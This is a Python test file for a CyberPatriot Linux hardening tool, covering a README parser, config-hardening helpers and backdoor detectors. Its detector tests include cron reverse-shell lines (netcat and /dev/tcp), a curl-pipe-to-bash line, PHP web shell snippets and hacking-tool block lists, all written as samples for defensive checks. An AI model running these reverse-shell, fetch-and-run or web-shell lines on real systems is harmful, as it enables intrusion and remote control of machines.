"""Tests for the README parser and the config-editing helpers.

They never touch the computer. Run from the cp-linux folder:
    python3 -m unittest discover -s tests -v
"""
import sys
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))

import cp_core  # noqa: E402
import cp_readme  # noqa: E402

MINT_README = """
<html><body>
<h1>CyberPatriot Round 2 Linux Mint 21 README</h1>
<h2>Competition Scenario</h2>
<p>This company's security policies require that all user accounts be password protected.
The presence of any non-work related media files and "hacking tools" on any computers is strictly prohibited.
This computer is for official business use only by authorized users.</p>
<p>It is company policy to use only Linux Mint 21 on this computer. The only company approved firewall for
this computer is UFW.</p>
<p>Management has asked you to create a group called "marketing" and add the following users to it:
tessa, gideon, elsie, delaney.</p>
<p>Add bselmy to the group queensguard.</p>
<p>Create a new administrator account for tchalla. User tchalla must change their password at next login.</p>
<p>Management has instructed you to configure the FTP server to allow users to log in only as anonymous.</p>
<h2>Critical Services:</h2>
<ul><li>VSFTPD</li><li>OpenSSH Server</li></ul>
<h2>Authorized Administrators and Users</h2>
<pre>
<b>Authorized Administrators:</b>
beckett (you)
	password: Sup3rS3cret!
wells
	password: An0therOne
</pre>
<pre>
<b>Authorized Users:</b>
tessa
gideon
elsie
delaney
bselmy
briar
</pre>
<h2>Competition Guidelines</h2>
<p>Do not stop or disable the CCS Client service or process.</p>
</body></html>
"""

PLAIN_README = """README
Authorized Administrators:
alice (you)
password: hunter2hunter2
bob
password:
B0bsPassw0rd!

Authorized Users:
carol
dave

Critical Services:
None

Competition Guidelines
Do not remove any authorized users or their home directories.
"""


class ParserTests(unittest.TestCase):
    def test_mint_style_html(self):
        r = cp_readme.parse_readme(cp_readme.bytes_to_text(MINT_README.encode(), "x.html"), "test")
        self.assertEqual(r.admins, ["beckett", "wells", "tchalla"])
        self.assertEqual(r.you, "beckett")
        self.assertIn("briar", r.users)
        self.assertNotIn("beckett", r.users)
        self.assertEqual(r.groups["marketing"], ["tessa", "gideon", "elsie", "delaney"])
        self.assertIn("marketing", r.groups_to_create)
        self.assertEqual(r.groups["queensguard"], ["bselmy"])
        self.assertNotIn("queensguard", r.groups_to_create)
        self.assertEqual(r.new_accounts, {"tchalla": "admin"})
        self.assertEqual(r.change_at_next_login, ["tchalla"])
        self.assertEqual(r.firewall, "UFW")
        self.assertTrue(r.critical_section_found)
        self.assertIn("VSFTPD", r.critical_services)
        self.assertTrue(r.ssh_required)
        self.assertTrue(r.media_prohibited and r.hacking_tools_prohibited and r.business_only)
        self.assertTrue(any("anonymous" in s for s in r.instructions))

    def test_passwords_never_survive(self):
        for src in (MINT_README, PLAIN_README):
            r = cp_readme.parse_readme(cp_readme.bytes_to_text(src.encode(), "x.html"), "t")
            blob = r.text + " ".join(r.instructions) + " ".join(r.admins + r.users)
            for secret in ("Sup3rS3cret", "An0therOne", "hunter2", "B0bsPassw0rd"):
                self.assertNotIn(secret, blob)

    def test_plain_text(self):
        r = cp_readme.parse_readme(PLAIN_README, "t")
        self.assertEqual(r.admins, ["alice", "bob"])
        self.assertEqual(r.users, ["carol", "dave"])
        self.assertEqual(r.critical_services, [])
        self.assertTrue(r.critical_section_found)

    def test_real_debian_readme_if_present(self):
        files = list(HERE.parent.parent.glob("*Debian 12 README*.mhtml"))
        if not files:
            self.skipTest("saved Debian README not in the parent folder")
        text, src = cp_readme.load_readme_text(str(files[0]))
        r = cp_readme.parse_readme(text, src)
        self.assertEqual(len(r.admins), 7)
        self.assertEqual(len(r.users), 13)
        self.assertEqual(r.you, "pparker")
        self.assertEqual(r.critical_services, ["sshd"])
        self.assertEqual((r.browser, r.firewall, r.display_manager), ("Chromium", "UFW", "LightDM"))
        self.assertTrue(r.ssh_required and r.root_login_forbidden)

    def test_desktop_shortcut_url(self):
        tmp = HERE / "_tmp_readme.desktop"
        tmp.write_text("[Desktop Entry]\nType=Application\nExec=x-www-browser \"https://www.example.org/readme-x\"\n")
        try:
            self.assertEqual(cp_readme.url_from_desktop_file(tmp), "https://www.example.org/readme-x")
        finally:
            tmp.unlink()


class HelperTests(unittest.TestCase):
    def test_set_directive_replaces_and_comments_duplicates(self):
        t = "PASS_MAX_DAYS\t99999\n# PASS_MAX_DAYS 5\nPASS_MAX_DAYS 1\n"
        out = cp_core.set_directive(t, "PASS_MAX_DAYS", "PASS_MAX_DAYS\t90")
        self.assertEqual(out.count("\nPASS_MAX_DAYS\t90") + out.startswith("PASS_MAX_DAYS\t90"), 1)
        self.assertIn("# [cyberpatriot] PASS_MAX_DAYS 1", out)
        self.assertIn("# PASS_MAX_DAYS 5", out)

    def test_set_directive_appends(self):
        out = cp_core.set_directive("a = 1\n", "net.ipv4.tcp_syncookies", "net.ipv4.tcp_syncookies = 1", r"\s*=")
        self.assertTrue(out.endswith("net.ipv4.tcp_syncookies = 1\n"))

    def test_pam_nullok_and_options(self):
        auth = "auth\t[success=1 default=ignore]\tpam_unix.so nullok\nauth\trequisite\t\t\tpam_deny.so\n"
        out = cp_core.edit_pam_lines(auth, "auth", "pam_unix.so", {}, remove=("nullok",))
        self.assertNotIn("nullok", out)
        self.assertIn("[success=1 default=ignore]", out)
        pw = "password\t[success=1 default=ignore]\tpam_unix.so obscure yescrypt minlen=8\n"
        out = cp_core.edit_pam_lines(pw, "password", "pam_unix.so", {"remember": "5", "minlen": "12"})
        self.assertIn("minlen=12", out)
        self.assertIn("remember=5", out)
        self.assertNotIn("minlen=8", out)
        # already stricter values are kept
        out = cp_core.edit_pam_lines(pw.replace("minlen=8", "minlen=14"), "password", "pam_unix.so", {"minlen": "12"})
        self.assertIn("minlen=14", out)

    def test_ssh_harden(self):
        t = "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin yes\n#PermitEmptyPasswords no\nMatch User x\n  X11Forwarding yes\n"
        out = cp_core.ssh_harden_text(t, True)
        self.assertTrue(out.startswith("# BEGIN cyberpatriot"))
        self.assertIn("PermitRootLogin no\n", out)
        self.assertIn("# [cyberpatriot] PermitRootLogin yes", out)
        self.assertIn("# [cyberpatriot] X11Forwarding yes", out)
        # running it twice gives the same result
        self.assertEqual(cp_core.ssh_harden_text(out, True), out)

    def test_hacking_regex(self):
        for p in ("nmap", "wireshark", "ophcrack", "ettercap-graphical", "john", "hydra", "netcat-traditional"):
            self.assertTrue(cp_core.RE_HACKING.match(p), p)
        for p in ("freeciv", "aisleriot", "gnome-mines"):
            self.assertTrue(cp_core.RE_GAMES.match(p), p)
        for p in ("netcat-openbsd", "openssh-server", "chromium", "cracklib-runtime"):
            self.assertFalse(cp_core.RE_HACKING.match(p), p)

    def test_tool_name_regex(self):
        self.assertTrue(cp_core.TOOL_NAME_RE.search("pyrdp-master.zip"))
        self.assertTrue(cp_core.TOOL_NAME_RE.search("nmap-7.9.tar.gz"))
        self.assertFalse(cp_core.TOOL_NAME_RE.search("XGetDeviceButtonMapping.3.gz"))
        self.assertFalse(cp_core.TOOL_NAME_RE.search("cracklib-check.8.gz"))

    def test_backdoor_regex(self):
        for line in ("* * * * * root /usr/bin/nc.traditional -lvp 4444 -e /bin/bash",
                     "@reboot bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
                     "*/5 * * * * curl http://x/y.sh | bash"):
            self.assertTrue(cp_core.BACKDOOR_RE.search(line), line)
        for line in ("17 * * * * root cd / && run-parts --report /etc/cron.hourly",
                     "0 3 * * * root /usr/bin/apt-get update"):
            self.assertFalse(cp_core.BACKDOOR_RE.search(line), line)

    def test_password_strength(self):
        self.assertFalse(cp_core.strong("short1!A"))
        self.assertFalse(cp_core.strong("alllowercaseletters"))
        self.assertTrue(cp_core.strong("Gr8-Secure-Pass!"))
        self.assertTrue(cp_core.strong(cp_core.gen_password()))


import cp_platinum  # noqa: E402
import cp_forensics  # noqa: E402


class PlatinumHelperTests(unittest.TestCase):
    def test_readme_allows(self):
        self.assertTrue(cp_platinum.readme_allows(
            "Configure the FTP server to allow users to log in only as anonymous.", "anonymous"))
        self.assertFalse(cp_platinum.readme_allows("Anonymous FTP must be disabled.", "anonymous"))
        self.assertFalse(cp_platinum.readme_allows("Nothing about it here.", "anonymous"))

    def test_vsftpd_kv(self):
        t = "anonymous_enable=YES\n#anonymous_enable=NO\nlocal_enable=YES\n"
        new = cp_platinum.kv_set(t, "anonymous_enable", "NO")
        self.assertIn("anonymous_enable=NO", new.splitlines()[0])
        self.assertNotIn("anonymous_enable=YES", new)
        self.assertIn("chroot_local_user=YES", cp_platinum.kv_set(new, "chroot_local_user", "YES"))

    def test_apache(self):
        t = ("<Directory /var/www/>\n\tOptions Indexes FollowSymLinks\n</Directory>\n"
             "    Options +Indexes\nOptions -Indexes\nServerTokens OS\nServerSignature On\nTraceEnable On\n"
             "\tSSLProtocol all -SSLv3\n")
        new = cp_platinum.apache_global_fixes(cp_platinum.apache_no_indexes(t))
        self.assertIn("\tOptions FollowSymLinks", new)
        self.assertIn("    Options None", new)
        self.assertIn("Options -Indexes", new)
        self.assertIn("ServerTokens Prod", new)
        self.assertIn("ServerSignature Off", new)
        self.assertIn("TraceEnable Off", new)
        self.assertIn("SSLProtocol all -SSLv3 -TLSv1 -TLSv1.1", new)
        self.assertEqual(cp_platinum.apache_no_indexes(new), new)

    def test_nginx(self):
        t = ("http {\n\t# server_tokens off;\n\tssl_protocols TLSv1 TLSv1.1 TLSv1.2;\n}\n"
             "server {\n  autoindex on;\n}\n")
        new = cp_platinum.nginx_harden(t, True)
        self.assertIn("\tserver_tokens off;", new)
        self.assertIn("ssl_protocols TLSv1.2;", new)
        self.assertIn("autoindex off;", new)
        t2 = cp_platinum.nginx_harden("events {}\nhttp {\n}\n", True)
        self.assertIn("http {\n\tserver_tokens off;", t2)

    def test_samba(self):
        t = ("[global]\n   workgroup = WORKGROUP\n   server min protocol = NT1\n\n"
             "[share]\n   path = /srv/share\n   guest ok = yes\n   public = Yes\n")
        new = cp_platinum.smb_harden(t, allow_guest=False)
        self.assertIn("server min protocol = SMB2", new)
        self.assertNotIn("NT1", new)
        self.assertIn("restrict anonymous = 2", new)
        self.assertIn("guest ok = no", new)
        self.assertIn("public = no", new)
        self.assertLess(new.index("restrict anonymous"), new.index("[share]"))
        keep = cp_platinum.smb_harden(t, allow_guest=True)
        self.assertIn("guest ok = yes", keep)
        self.assertEqual(cp_platinum.smb_harden(new, False), new)

    def test_pg_hba(self):
        t = "local all postgres trust\nhost all all 0.0.0.0/0 trust\n# local all all trust\n"
        new = cp_platinum.pg_hba_no_trust(t)
        self.assertIn("local all postgres peer", new)
        self.assertIn("host all all 0.0.0.0/0 scram-sha-256", new)
        self.assertIn("# local all all trust", new)

    def test_bind(self):
        t = 'options {\n\tdirectory "/var/cache/bind";\n};\n'
        new = cp_platinum.bind_options_harden(t)
        self.assertIn('version "none";', new)
        self.assertIn("allow-transfer { none; };", new)
        self.assertEqual(cp_platinum.bind_options_harden(new), new)

    def test_dpkg_verify(self):
        out = "??5??????   /usr/bin/sudo\n??5?????? c /etc/sudoers\nmissing     /usr/share/doc/x\n"
        self.assertEqual(cp_platinum.parse_dpkg_verify(out), ["/usr/bin/sudo"])

    def test_pam_backdoors(self):
        bad = "auth sufficient pam_permit.so\nauth optional pam_exec.so /tmp/x\n"
        self.assertEqual(len(cp_platinum.pam_backdoor_lines("common-auth", bad)), 2)
        normal = ("auth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\n"
                  "auth required pam_permit.so\n")
        self.assertEqual(cp_platinum.pam_backdoor_lines("common-auth", normal), [])
        self.assertEqual(cp_platinum.pam_backdoor_lines("su", "auth sufficient pam_rootok.so\n"), [])
        self.assertEqual(len(cp_platinum.pam_backdoor_lines("sshd", "auth sufficient pam_rootok.so\n")), 1)

    def test_webshell(self):
        for s in ("<?php system($_GET['cmd']); ?>", "<?php eval(base64_decode('aGk=')); ?>",
                  "<?php $_POST['a']($_POST['b']); ?>", "<?php echo `$_GET[c]`; ?>"):
            self.assertTrue(cp_platinum.WEBSHELL_RE.search(s), s)
        for s in ("<?php echo 'hello'; ?>", "<?php $x = base64_decode($data); ?>"):
            self.assertFalse(cp_platinum.WEBSHELL_RE.search(s), s)

    def test_gtfo(self):
        for n in ("find", "python3", "python3.11", "vim.basic", "bash", "nmap"):
            self.assertTrue(cp_platinum.GTFO_SUID.match(n), n)
        for n in ("passwd", "sudo", "su", "mount", "chfn", "pkexec", "fusermount3"):
            self.assertFalse(cp_platinum.GTFO_SUID.match(n), n)

    def test_php_disable_functions_regex(self):
        import re
        t = "disable_functions =\n; This directive allows you to disable certain classes.\nx = 1\n"
        m = re.search(r"(?m)^[ \t]*disable_functions[ \t]*=[ \t]*([^\n;]*)", t)
        self.assertEqual(m.group(1).strip(), "")

    def test_decode(self):
        res = dict(cp_forensics.decode_all("aGVsbG8gd29ybGQ="))
        self.assertEqual(res["base64"], "hello world")
        self.assertEqual(dict(cp_forensics.decode_all("68656c6c6f"))["hex"], "hello")
        self.assertEqual(dict(cp_forensics.decode_all("uryyb"))["rot13"], "hello")
        self.assertEqual(dict(cp_forensics.decode_all("01101000 01101001"))["binary"], "hi")


if __name__ == "__main__":
    unittest.main()
